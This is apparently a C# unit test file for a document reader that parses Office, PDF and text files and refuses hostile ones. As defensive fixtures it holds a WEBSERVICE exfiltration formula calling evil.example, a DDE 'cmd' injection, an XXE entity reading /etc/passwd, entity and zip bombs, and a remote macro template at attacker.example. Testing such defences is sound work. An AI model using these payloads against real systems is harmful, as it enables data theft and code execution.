using System.IO.Compression;
using System.Text;
using VoxStride.Core.Documents;
using Xunit;
using static VoxStride.Tests.Intelligence.DocumentFixtures;

namespace VoxStride.Tests.Intelligence;

/// <summary>U5: reading Word, Excel, PowerPoint, PDF and text files with references, and refusing hostile files (A11).</summary>
public sealed class DocumentReaderTests
{
    private static DocumentExtract Read(byte[] b, string ext, DocumentLimits? l = null) => DocumentReader.Read(b, ext, l ?? DocumentLimits.Default, CancellationToken.None);

    private static string Code(Action a)
    {
        try { a(); return "none"; }
        catch (DocumentRejectedException ex) { return ex.Code; }
    }

    // ------------------------------------------------------------ Word
    [Fact]
    public void Docx_headings_tables_tracked_changes_and_references()
    {
        var x = Read(RichDocx(), ".docx");
        var b = x.Blocks;
        Assert.Contains(b, z => z.Kind == "heading" && z.Text == "Annual Review" && z.Level == 1 && z.Ref == "para 1");
        Assert.Contains(b, z => z.Kind == "heading" && z.Text == "Findings" && z.Level == 2);          // localised style id, English built-in name
        Assert.Contains(b, z => z.Kind == "paragraph" && z.Text == "Revenue grew sharply in Q3." && z.Section == "Findings"); // inserted kept, deleted dropped
        Assert.Contains(b, z => z.Kind == "table-row" && z.Ref == "table 1 row 2" && z.Text == "North | 1200");
        Assert.Contains(b, z => z.Text == "Inside a content control");
        Assert.Contains(b, z => z.Kind == "header" && z.Text == "Confidential");
        Assert.Single(x.Tables);
        Assert.Contains("tracked-changes", x.Flags);
        Assert.Contains("comments", x.Flags);
        Assert.True(x.Complete);
        // injected instructions are returned as plain text (the tool marks the whole result untrusted)
        Assert.Contains(b, z => z.Text == Injection);
    }

    [Fact]
    public void Docx_written_by_the_writer_reads_back_block_for_block()
    {
        var (bytes, expected) = DocxWriter.Build("# Plan\nIntro with **bold** text.\n- one\n- two\n| A | B |\n|---|---|\n| 1 | 2 |\n### Deep", "Title here");
        var x = Read(bytes, ".docx");
        Assert.Equal(string.Join("\n", expected.Select(e => e.Kind + ":" + e.Level + ":" + e.Text)), string.Join("\n", x.Blocks.Select(z => z.Kind + ":" + (z.Kind == "heading" ? z.Level : 0) + ":" + z.Text)));
        Assert.Contains(x.Blocks, z => z.Text == "Intro with bold text.");
    }

    // ------------------------------------------------------------ Excel
    [Fact]
    public void Xlsx_cells_formulas_cached_values_shared_formulas_dates_and_hidden_sheets()
    {
        var x = Read(SalesWorkbook(), ".xlsx");
        Assert.Equal("Sales,Secret", string.Join(",", x.Sheets));
        var cell = x.Cells.ToDictionary(c => c.Sheet + "!" + c.Ref);
        Assert.Equal("Item", cell["Sales!A1"].Value);
        Assert.Equal("Gadget", cell["Sales!A3"].Value);                  // rich-text shared string
        Assert.Equal("B2*C2", cell["Sales!D2"].Formula);
        Assert.Equal("7", cell["Sales!D2"].Value);                        // stored (cached) value, never recalculated
        Assert.Equal("B3*C3", cell["Sales!D3"].Formula);                 // shared formula translated to its own row
        Assert.Equal("2026-03-01", cell["Sales!A4"].Display);            // custom date format dd/mm/yyyy
        Assert.Equal("hidden value", cell["Secret!A1"].Value);
        Assert.Contains("hidden-sheets", x.Flags);
        Assert.Contains(x.Blocks, b => b.Ref == "Sales!A2:D2" && b.Text.Contains("D2: =B2*C2 → 7", StringComparison.Ordinal));
        Assert.Equal("sheet_not_found", Code(() => DocumentReader.Read(SalesWorkbook(), ".xlsx", DocumentLimits.Default, default, "Nope")));
    }

    [Fact]
    public void Xlsx_risky_formulas_and_external_links_are_flagged_not_calculated()
    {
        var rows = """<row r="1"><c r="A1"><f>WEBSERVICE("http://evil.example/?d="&amp;B1)</f><v>0</v></c><c r="B1" t="str"><f>cmd|' /C calc'!A0</f><v>#N/A</v></c><c r="C1"><f>[1]Rates!A1*2</f><v>4</v></c></row>""";
        var bytes = Xlsx(Sheet(rows), wbRelsExtra: $"""<Relationship Id="rId9" Type="{R}/externalLink" Target="externalLinks/externalLink1.xml"/>""",
            extra: [("xl/externalLinks/externalLink1.xml", "<externalLink xmlns=\"" + S + "\"/>"),
                    ("xl/externalLinks/_rels/externalLink1.xml.rels", $"""<Relationships xmlns="{PR}"><Relationship Id="rId1" Type="{R}/externalLinkPath" Target="file:///C:/secret/rates.xlsx" TargetMode="External"/></Relationships>""")]);
        var x = Read(bytes, ".xlsx");
        Assert.Contains("risky-formulas", x.Flags);
        Assert.Contains("external-links", x.Flags);
        Assert.Contains(x.ExternalTargets, t => t.Contains("rates.xlsx", StringComparison.Ordinal));
        Assert.Equal("0", x.Cells.Single(c => c.Sheet == "Sales" && c.Ref == "A1").Value);    // cached value only
    }

    // ------------------------------------------------------------ PowerPoint
    [Fact]
    public void Pptx_slide_numbers_titles_bullets_and_notes()
    {
        var (bytes, _) = PptxWriter.Build([new SlideSpec("Intro", ["a", "b"], "say hello"), new SlideSpec("Middle", [], null), new SlideSpec("End", ["c"], null)]);
        var x = Read(bytes, ".pptx");
        Assert.Equal(3, x.SlideCount);
        Assert.Equal("slide 1|slide-title|Intro;slide 1|slide-text|a\nb;slide 1 notes|notes|say hello;slide 2|slide-title|Middle;slide 3|slide-title|End;slide 3|slide-text|c",
            string.Join(";", x.Blocks.Select(b => $"{b.Ref}|{b.Kind}|{b.Text}")));
    }

    // ------------------------------------------------------------ PDF
    [Fact]
    public void Pdf_text_with_page_numbers_uncompressed_and_flate()
    {
        var pdf = Pdf([new PdfPage(Text("Invoice 1001 total 250.00") + Text("Caf\u00e9 \u0093quoted\u0094", 680)),
                       new PdfPage(Text("Second page (compressed)"), Compress: true),
                       new PdfPage("BT /F1 12 Tf 72 700 Td [(Kern)-120(ed)-400(words)] TJ T* (next line) Tj ET")]);
        var x = Read(pdf, ".pdf");
        Assert.Equal(3, x.Pages.Count);
        Assert.All(x.Pages, p => Assert.Equal("complete", p.Status));
        Assert.True(x.Complete);
        Assert.Equal("Invoice 1001 total 250.00\nCafé “quoted”", x.Blocks.Single(b => b.Ref == "page 1").Text); // WinAnsi 0x93/0x94
        Assert.Equal("Second page (compressed)", x.Blocks.Single(b => b.Ref == "page 2").Text);
        Assert.Equal("Kerned words\nnext line", x.Blocks.Single(b => b.Ref == "page 3").Text);
    }

    [Fact]
    public void Pdf_composite_font_uses_its_unicode_map()
    {
        var x = Read(Pdf([new PdfPage("BT /F2 12 Tf 72 700 Td <000100020003> Tj ET BT /F2 12 Tf 72 680 Td <001000110012> Tj ET")]), ".pdf");
        Assert.Equal("complete", x.Pages[0].Status);
        Assert.Equal("Hi!\nABC", x.Blocks.Single().Text);
    }

    [Fact]
    public void Pdf_without_a_unicode_map_is_reported_never_complete()
    {
        var x = Read(Pdf([new PdfPage(Text("Readable part") + "BT /F2 12 Tf 72 600 Td <00010002> Tj ET")], type0ToUnicode: false), ".pdf");
        Assert.Equal("partial", x.Pages[0].Status);
        Assert.False(x.Complete);
        Assert.Contains("Readable part", x.Blocks.Single().Text, StringComparison.Ordinal);
        Assert.Contains(x.Warnings, w => w.Contains("couldn't be decoded", StringComparison.Ordinal));
    }

    [Fact]
    public void Pdf_scanned_page_is_reported_with_its_number()
    {
        var x = Read(Pdf([new PdfPage(Text("Typed page")), new PdfPage("q 595 0 0 842 0 0 cm /Im1 Do Q", Image: true)]), ".pdf");
        Assert.Equal("complete", x.Pages[0].Status);
        Assert.Equal("no_text", x.Pages[1].Status);
        Assert.Contains("scanned", x.Pages[1].Reason!, StringComparison.Ordinal);
        Assert.Contains("scanned-pages", x.Flags);
        Assert.False(x.Complete);
    }

    [Fact]
    public void Pdf_objects_inside_object_streams_are_found()
    {
        var x = Read(Pdf([new PdfPage(Text("From an object stream font"))], fontInObjectStream: true), ".pdf");
        Assert.Equal("From an object stream font", x.Blocks.Single().Text);
        Assert.True(x.Complete);
    }

    [Fact]
    public void Pdf_many_pages_in_one_object_stream_are_decoded_once_within_budget()
    {
        // 200 page objects and their font live in one compressed object stream; decoding it again per object would
        // count ~200x its size against the decompression budget and refuse a normal file
        var b = new PdfBuilder();
        var cat = b.Reserve(); var pages = b.Reserve();
        var content = b.Stream("", Encoding.Latin1.GetBytes(Text("Same text")));
        var objects = new List<(int Num, string Body)> { (5000, "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>") };
        for (var i = 0; i < 200; i++)
            objects.Add((5001 + i, $"<< /Type /Page /Parent {pages} 0 R /Resources << /Font << /F1 5000 0 R >> /Padding ({new string('x', 200)}) >> /Contents {content} 0 R >>"));
        var header = new StringBuilder(); var bodies = new StringBuilder();
        foreach (var (num, body) in objects) { header.Append($"{num} {bodies.Length} "); bodies.Append(body).Append('\n'); }
        var data = Encoding.Latin1.GetBytes(header.ToString() + bodies);
        b.Stream($"/Type /ObjStm /N {objects.Count} /First {header.Length} /Filter /FlateDecode", Flate(data));
        b.Set(pages, $"<< /Type /Pages /Kids [{string.Join(" ", Enumerable.Range(5001, 200).Select(n => n + " 0 R"))}] /Count 200 >>");
        b.Set(cat, $"<< /Type /Catalog /Pages {pages} 0 R >>");
        var limits = new DocumentLimits { MaxTotalUncompressed = data.Length * 20L };
        var x = Read(b.Build(cat), ".pdf", limits);
        Assert.Equal(200, x.Pages.Count);
        Assert.All(x.Blocks, blk => Assert.Equal("Same text", blk.Text));
        Assert.True(x.Complete);
    }

    [Fact]
    public void Pdf_encrypted_or_damaged_is_refused_with_a_reason()
    {
        Assert.Equal("encrypted", Code(() => Read(Pdf([new PdfPage(Text("secret"))], trailerExtra: "/Encrypt << /Filter /Standard /V 2 >> "), ".pdf")));
        Assert.Equal("corrupt", Code(() => Read(Encoding.ASCII.GetBytes("this is not a pdf"), ".pdf")));
        Assert.Equal("corrupt", Code(() => Read(Encoding.ASCII.GetBytes("%PDF-1.4\n garbage without objects"), ".pdf")));
        var truncated = Pdf([new PdfPage(Text("cut"))]);
        Assert.NotEqual("none", Code(() => Read(truncated[..(truncated.Length / 3)], ".pdf")));
    }

    // ------------------------------------------------------------ text formats
    [Fact]
    public void Csv_json_markdown_with_references_and_formula_like_cells_flagged()
    {
        var csv = Read(Encoding.UTF8.GetBytes("\uFEFFname,amount\n\"Smith, J\",10\n=HYPERLINK(\"http://x\"),5\n"), ".csv");
        Assert.Equal("row 2", csv.Blocks[1].Ref);
        Assert.Equal("Smith, J | 10", csv.Blocks[1].Text);
        Assert.Contains("formula-like-cells", csv.Flags);
        var md = Read(Encoding.UTF8.GetBytes("# Title\n\ntext line\n## Sub\nmore"), ".md");
        Assert.Contains(md.Blocks, b => b.Kind == "heading" && b.Level == 2 && b.Ref == "line 4");
        Assert.Equal("corrupt", Code(() => Read(Encoding.UTF8.GetBytes("{\"a\": "), ".json")));
        Assert.Equal("corrupt", Code(() => Read(Encoding.UTF8.GetBytes(new string('[', 200) + new string(']', 200)), ".json"))); // depth
    }

    // ------------------------------------------------------------ A11: hostile files
    [Fact]
    public void Zip_bomb_is_refused_by_real_decompressed_size_not_declared_size()
    {
        var zeros = new byte[40 * 1024 * 1024];
        var bomb = ZipBytes(("[Content_Types].xml", Encoding.UTF8.GetBytes("<Types/>")), ("_rels/.rels", Encoding.UTF8.GetBytes($"<Relationships xmlns=\"{PR}\"><Relationship Id=\"r\" Type=\"{R}/officeDocument\" Target=\"word/document.xml\"/></Relationships>")),
            ("word/document.xml", zeros));
        Assert.True(bomb.Length < 200_000);
        Assert.Equal("zip_bomb", Code(() => Read(bomb, ".docx")));
        // total budget across many parts that are each small
        var padded = Encoding.UTF8.GetBytes("<Relationships xmlns=\"" + PR + "\"/>" + new string(' ', 1024 * 1024)); // each part is valid and small
        var many = ZipBytes(Enumerable.Range(0, 30).Select(i => ($"x/_rels/p{i}.xml.rels", padded)).ToArray());
        Assert.Equal("zip_bomb", Code(() => Read(many, ".xlsx", new DocumentLimits { MaxTotalUncompressed = 8 * 1024 * 1024 })));
    }

    [Fact]
    public void Too_many_entries_is_refused_before_the_zip_directory_is_built()
    {
        var many = ZipBytes(Enumerable.Range(0, 300).Select(i => ($"p{i}.xml", Array.Empty<byte>())).ToArray());
        Assert.Equal("zip_bomb", Code(() => Read(many, ".docx", new DocumentLimits { MaxEntries = 200 })));
        Assert.Equal(300, SafePackage.CentralDirectoryEntryCount(many));
    }

    [Fact]
    public void Dtd_external_entities_and_entity_expansion_are_refused()
    {
        var xxe = """<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&x;</w:t></w:r></w:p></w:body></w:document>""";
        Assert.Equal("dtd_refused", Code(() => Read(Docx(xxe), ".docx")));
        var laughs = """<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;"><!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&c;</w:t></w:r></w:p></w:body></w:document>""";
        Assert.Equal("dtd_refused", Code(() => Read(Docx(laughs), ".docx")));
    }

    [Fact]
    public void Excessive_nesting_is_refused()
    {
        var deep = DocxBody(string.Concat(Enumerable.Repeat("<w:sdt><w:sdtContent>", 200)) + P("x") + string.Concat(Enumerable.Repeat("</w:sdtContent></w:sdt>", 200)));
        Assert.Equal("too_deep", Code(() => Read(Docx(deep), ".docx")));
    }

    [Fact]
    public void Encrypted_office_files_and_old_binary_formats_are_identified()
    {
        var ole = new byte[1024];
        new byte[] { 0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1 }.CopyTo(ole, 0);
        Encoding.Unicode.GetBytes("EncryptedPackage").CopyTo(ole, 600);
        Assert.Equal("encrypted", Code(() => Read(ole, ".xlsx")));
        var legacy = new byte[1024];
        new byte[] { 0xD0, 0xCF, 0x11, 0xE0 }.CopyTo(legacy, 0);
        Assert.Equal("unsupported", Code(() => Read(legacy, ".docx")));
        Assert.Equal("corrupt", Code(() => Read(RichDocx()[..500], ".docx")));
    }

    [Fact]
    public void Macros_embedded_objects_and_remote_templates_are_reported_never_run()
    {
        var docm = Docx(DocxBody(P("Body text")), $"""<Relationship Id="rT" Type="{R}/attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/>""",
            ("word/vbaProject.bin", "Attribute VB_Name = \"AutoOpen\""), ("word/embeddings/oleObject1.bin", "MZ"));
        var x = Read(docm, ".docm");
        Assert.Contains("macros", x.Flags);
        Assert.Contains("embedded-objects", x.Flags);
        Assert.Contains("external-links", x.Flags);
        Assert.Contains(x.ExternalTargets, t => t.StartsWith("attachedTemplate: https://attacker.example", StringComparison.Ordinal));
        Assert.Equal("Body text", x.Blocks.Single(b => b.Kind == "paragraph").Text);
    }

    [Fact]
    public void Time_budget_and_cancellation_stop_a_read()
    {
        Assert.Equal("too_slow", Code(() => Read(RichDocx(), ".docx", new DocumentLimits { TimeBudget = TimeSpan.FromTicks(-1) })));
        using var cts = new CancellationTokenSource();
        cts.Cancel();
        Assert.Throws<OperationCanceledException>(() => DocumentReader.Read(RichDocx(), ".docx", DocumentLimits.Default, cts.Token));
    }

    [Fact]
    public void Pdf_flate_bomb_is_refused()
    {
        var b = new PdfBuilder();
        var cat = b.Reserve(); var pages = b.Reserve();
        var content = b.Stream("/Filter /FlateDecode", Flate(new byte[80 * 1024 * 1024]));
        var page = b.Add($"<< /Type /Page /Parent {pages} 0 R /Contents {content} 0 R >>");
        b.Set(pages, $"<< /Type /Pages /Kids [{page} 0 R] /Count 1 >>");
        b.Set(cat, $"<< /Type /Catalog /Pages {pages} 0 R >>");
        Assert.Equal("zip_bomb", Code(() => Read(b.Build(cat), ".pdf")));
    }

    [Fact]
    public void Pdf_page_tree_cycles_do_not_hang()
    {
        var b = new PdfBuilder();
        var cat = b.Reserve(); var pages = b.Reserve();
        var content = b.Stream("", Encoding.Latin1.GetBytes(Text("ok")));
        var font = b.Add("<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>");
        var page = b.Add($"<< /Type /Page /Parent {pages} 0 R /Resources << /Font << /F1 {font} 0 R >> >> /Contents {content} 0 R >>");
        b.Set(pages, $"<< /Type /Pages /Kids [{page} 0 R {pages} 0 R] /Count 1 >>"); // points to itself
        b.Set(cat, $"<< /Type /Catalog /Pages {pages} 0 R >>");
        var x = Read(b.Build(cat), ".pdf");
        Assert.Single(x.Pages);
        Assert.Equal("ok", x.Blocks.Single().Text);
    }

    // ------------------------------------------------------------ formulas
    [Theory]
    [InlineData("SUM(A1:A3)", 6)]
    [InlineData("=A1+A2*A3", 7)]
    [InlineData("(A1+A2)*A3", 9)]
    [InlineData("AVERAGE(A1:A3)-1", 1)]
    [InlineData("ROUND(2.675,2)", 2.68)]
    [InlineData("ROUND(1234,-2)", 1200)]
    [InlineData("MAX(A1:A3)^2", 9)]
    [InlineData("-A1+50%", -0.5)]
    [InlineData("SUM(Other!B1,A1)", 11)]
    public void Formula_evaluator_matches_hand_calculated_values(string formula, double expected)
    {
        var ev = new FormulaEvaluator((sheet, r) => sheet == "Other" ? EvalCell.Of(10) : r.Col == 0 && r.Row <= 3 ? EvalCell.Of(r.Row) : EvalCell.Empty);
        Assert.True(ev.TryEvaluate(formula, out var v), formula);
        Assert.Equal(expected, v, 9);
    }

    [Theory]
    [InlineData("A1/0")]
    [InlineData("WEBSERVICE(\"x\")")]
    [InlineData("A1+")]
    [InlineData("VLOOKUP(1,A1:B2,2)")]
    public void Formula_evaluator_refuses_what_it_cannot_compute(string formula)
    {
        var ev = new FormulaEvaluator((_, _) => EvalCell.Of(1));
        Assert.False(ev.TryEvaluate(formula, out _));
    }

    [Theory]
    [InlineData("SUM(B2:B9)", true)]
    [InlineData("IF(A1>0,\"yes\",\"no\")", true)]
    [InlineData("WEBSERVICE(\"http://x\")", false)]
    [InlineData("HYPERLINK(\"http://x\",\"click\")", false)]
    [InlineData("cmd|' /C calc'!A0", false)]
    [InlineData("[1]Sheet1!A1", false)]
    [InlineData("'C:\\x\\[a.xlsx]S'!A1", false)]
    [InlineData("INDIRECT(\"A1\")", false)]
    [InlineData("SUM(A1", false)]
    [InlineData("VLOOKUP(1,A1:B2,2)", false)]
    public void Formula_policy_allows_only_plain_calculations(string formula, bool allowed) =>
        Assert.Equal(allowed, FormulaPolicy.CanWrite(formula, out _));

    [Fact]
    public void Shared_formula_shift_keeps_anchors_strings_and_sheet_names()
    {
        Assert.Equal("B5*$C$2+'Q1 A1'!D5&\"A1\"", FormulaText.Shift("B2*$C$2+'Q1 A1'!D2&\"A1\"", 3, 0));
        Assert.Equal("SUM(C2:C4)+LOG10(B2)", FormulaText.Shift("SUM(B2:B4)+LOG10(A2)", 0, 1));
    }
}
